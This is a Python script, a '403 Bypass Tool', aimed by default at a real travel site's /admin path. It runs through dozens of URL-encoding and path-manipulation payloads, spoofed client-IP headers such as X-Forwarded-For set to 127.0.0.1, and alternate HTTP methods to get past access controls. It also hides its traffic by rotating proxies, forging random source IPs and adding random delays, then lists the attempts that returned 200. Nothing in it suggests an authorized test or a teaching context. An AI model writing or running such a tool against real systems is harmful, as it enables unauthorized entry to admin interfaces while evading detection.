import requests
import random
import time
import sys

requests.packages.urllib3.disable_warnings()

# ─────────────────────────────────────────
#  CONFIG
# ─────────────────────────────────────────
BASE   = "www.tripadvisor.com"   # Change this
PATH   = "/admin"                 # Change this
TARGET = BASE + PATH

DELAY_MIN = 0.5   # min delay between requests (seconds)
DELAY_MAX = 2.0   # max delay between requests (seconds)

PROXY_LIST = [
    # Add your proxies here
    # "http://proxy1:8080",
    # "http://proxy2:3128",
]

# ─────────────────────────────────────────
#  PROXY & IP HELPERS
# ─────────────────────────────────────────
def get_proxy():
    if not PROXY_LIST:
        return None
    p = random.choice(PROXY_LIST)
    return {"http": p, "https": p}

def random_ip():
    return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,255)}"

# ─────────────────────────────────────────
#  URL PAYLOADS
# ─────────────────────────────────────────
def build_payloads(base, path):
    p = path.strip("/")
    return [
        # Basic
        f"{base}/{p}",
        f"{base}/{p}/",
        f"{base}/{p}/.",
        f"{base}/{p}//",
        f"{base}/{p}/..",
        f"{base}/{p}///",

        # Case manipulation
        f"{base}/{p.upper()}",
        f"{base}/{p.capitalize()}",

        # Whitespace encoding
        f"{base}/{p}%20",
        f"{base}/{p}%09",
        f"{base}/{p}%00",

        # Double slash
        f"{base}//{p}",
        f"{base}/{p}//.",
        f"{base}//{p}/./",

        # Dot tricks
        f"{base}/.{path}",
        f"{base}/{p}/./",

        # Semicolon tricks
        f"{base}/{p}..;/",
        f"{base}/{p};/",
        f"{base}/{p}/.;/",
        f"{base}/..;/{p}",

        # Unicode / UTF-8
        f"{base}/{p}%2f",
        f"{base}/{p}%252f",
        f"{base}/{p}%ef%bc%8f",
        f"{base}/%2f{p}",

        # Double encoding
        f"{base}/%252e%252e/{p}",
        f"{base}/%2e%2e/{p}",

        # Extension tricks
        f"{base}/{p}.json",
        f"{base}/{p}.html",
        f"{base}/{p}.php",
        f"{base}/{p}.asp",
        f"{base}/{p}.aspx",
        f"{base}/{p}.txt",

        # API versioning
        f"{base}/v1/{p}",
        f"{base}/v2/{p}",
        f"{base}/v3/{p}",
        f"{base}/api/{p}",
        f"{base}/api/v1/{p}",
        f"{base}/api/v2/{p}",

        # Query tricks
        f"{base}/{p}?",
        f"{base}/{p}#",
        f"{base}/{p}/?anything=1",
        f"{base}/{p}?debug=true",
        f"{base}/{p}?show=true",

        # Null byte & special chars
        f"{base}/{p}%0a",
        f"{base}/{p}%0d",
        f"{base}/{p}%0d%0a",

        # Overlong encoding
        f"{base}/%c0%ae%c0%ae/{p}",

        # Tilde trick
        f"{base}/~{p}",
    ]

# ─────────────────────────────────────────
#  HEADER BYPASSES
# ─────────────────────────────────────────
def build_headers():
    rip = random_ip()
    return [
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Forwarded-For": rip},
        {"X-Forwarded-For": "localhost"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Real-IP": rip},
        {"X-Original-URL": PATH},
        {"X-Rewrite-URL": PATH},
        {"Referer": TARGET},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-Forwarded-Host": "127.0.0.1"},
        {"Client-IP": "127.0.0.1"},
        {"Client-IP": rip},
        {"True-Client-IP": "127.0.0.1"},
        {"Cluster-Client-IP": "127.0.0.1"},
        {"X-ProxyUser-Ip": "127.0.0.1"},
        {"X-Originating-IP": "127.0.0.1"},
        {"X-Remote-IP": "127.0.0.1"},
        {"X-Remote-Addr": "127.0.0.1"},
        {"X-Host": "127.0.0.1"},
        {"X-Forwarded-By": "127.0.0.1"},
        {"Content-Length": "0"},
        {"X-Original-URL": "/"},
    ]

# ─────────────────────────────────────────
#  HTTP METHODS
# ─────────────────────────────────────────
METHODS = ["GET", "POST", "PUT", "PATCH", "HEAD", "OPTIONS", "DELETE", "TRACE"]

# ─────────────────────────────────────────
#  REQUESTER
# ─────────────────────────────────────────
def check(url, method="GET", headers={}):
    try:
        # Always inject random IP headers
        base_headers = {
            "X-Forwarded-For": random_ip(),
            "X-Real-IP":       random_ip(),
            "Client-IP":       random_ip(),
        }
        base_headers.update(headers)

        r = requests.request(
            method, url,
            headers=base_headers,
            proxies=get_proxy(),
            verify=False,
            timeout=5,
            allow_redirects=False
        )
        time.sleep(random.uniform(DELAY_MIN, DELAY_MAX))  # delay
        return r.status_code, len(r.content)
    except Exception as e:
        return None, None

# ─────────────────────────────────────────
#  COLOR OUTPUT
# ─────────────────────────────────────────
GREEN  = "\033[92m"
YELLOW = "\033[93m"
RED    = "\033[91m"
PURPLE = "\033[95m"
RESET  = "\033[0m"

def color(code):
    if code == 200: return GREEN
    if code == 302: return YELLOW
    if code == 403: return RED
    if code == 500: return PURPLE
    return RESET

def log(code, size, label):
    if code is None:
        print(f"  [ERR] {label}")
        return
    mark = "✅" if code == 200 else "  "
    print(f"{mark} {color(code)}[{code}]{RESET} {label}  (size: {size})")

# ─────────────────────────────────────────
#  RESULTS TRACKER
# ─────────────────────────────────────────
successes = []

def log_track(code, size, label):
    log(code, size, label)
    if code == 200:
        successes.append(label)

# ─────────────────────────────────────────
#  MAIN
# ─────────────────────────────────────────
print(f"\n{'='*60}")
print(f"  403 Bypass Tool")
print(f"  Target : {TARGET}")
print(f"  Proxies: {len(PROXY_LIST)} loaded")
print(f"  Delay  : {DELAY_MIN}s - {DELAY_MAX}s")
print(f"{'='*60}")

print("\n[*] Testing URL Payloads...")
for url in build_payloads(BASE, PATH):
    code, size = check(url)
    log_track(code, size, url)

print("\n[*] Testing Header Bypasses...")
for h in build_headers():
    code, size = check(TARGET, headers=h)
    log_track(code, size, f"Header: {h}")

print("\n[*] Testing HTTP Methods...")
for method in METHODS:
    code, size = check(TARGET, method=method)
    log_track(code, size, f"Method: {method}")

# ─────────────────────────────────────────
#  SUMMARY
# ─────────────────────────────────────────
print(f"\n{'='*60}")
print(f"  ✅ Successful Bypasses: {len(successes)}")
for s in successes:
    print(f"     → {s}")
print(f"{'='*60}\n")